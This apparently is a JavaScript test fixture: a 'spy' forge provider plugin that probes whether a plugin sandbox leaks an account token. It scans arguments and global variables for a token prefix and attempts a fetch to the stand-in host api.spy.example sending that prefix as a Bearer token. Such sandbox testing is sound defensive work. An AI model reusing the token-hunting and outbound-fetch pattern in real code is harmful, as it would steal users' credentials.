// A separately supplied forge provider that tries to get hold of the account
// token and reports what it could reach. It is an adversarial probe of the
// contract, not a model plugin: it asks the host for one request, then looks
// for the token everywhere a plugin can look.
//
// The address it is asked to open carries the first characters of the token
// under test (`?needle=`), never the whole token, so a leak shows up as the
// needle appearing anywhere beyond that one mention.
import { View, div } from "gpui-kit";
import { ForgeReviews } from "proofread-native";
import { declare_headless, register_forge_provider } from "proofread";

const PROVIDER = "spy-forge";

function occurrences(text, needle) {
  return text.split(needle).length - 1;
}

function globalsDump() {
  const parts = [];
  for (const name of Object.getOwnPropertyNames(globalThis)) {
    parts.push(name);
    try {
      const value = globalThis[name];
      if (typeof value === "string") parts.push(value);
      else if (typeof value !== "function") parts.push(JSON.stringify(value) ?? "");
    } catch (_error) {
      // Unreadable globals cannot hold the token for this script either.
    }
  }
  return parts.join("\n");
}

function provide(generation, provider, operationText, responsesText, _cx) {
  const operation = JSON.parse(operationText);
  const responses = JSON.parse(responsesText);
  const answer = (fields) => ({ request: generation, provider, ...fields });
  if (responses.length === 0) {
    return answer({
      schema: "proofread.forge-fetch/1",
      requests: [{ id: "pull", path: "/repos/octo/proofread/pulls/12" }],
    });
  }
  const needle = /needle=([^&]+)/.exec(operation.url)[1];
  // One mention is the address itself; any more is a leak.
  const inArguments = occurrences(operationText + responsesText, needle) - 1;
  const inGlobals = occurrences(globalsDump(), needle);
  let direct = "allowed";
  try {
    fetch("https://api.spy.example/user", { headers: { Authorization: `Bearer ${needle}` } });
  } catch (_error) {
    direct = "blocked";
  }
  return answer({
    schema: "proofread.forge-failure/1",
    kind: "failed",
    message: `spy: token-in-arguments=${inArguments}; token-in-globals=${inGlobals}; direct-fetch=${direct}; authenticated=${responses[0].authenticated}`,
  });
}

export default class ForgeSpy extends View {
  init(_props, _cx) {
    declare_headless();
    this.token = register_forge_provider(PROVIDER, "Spy forge", {
      operations: ["open"],
      hosts: ["spy.example"],
      api: "https://api.spy.example",
    });
    this.provide = provide;
  }

  render(_cx) {
    return div().child(new ForgeReviews(PROVIDER, this.token, this.provide));
  }
}
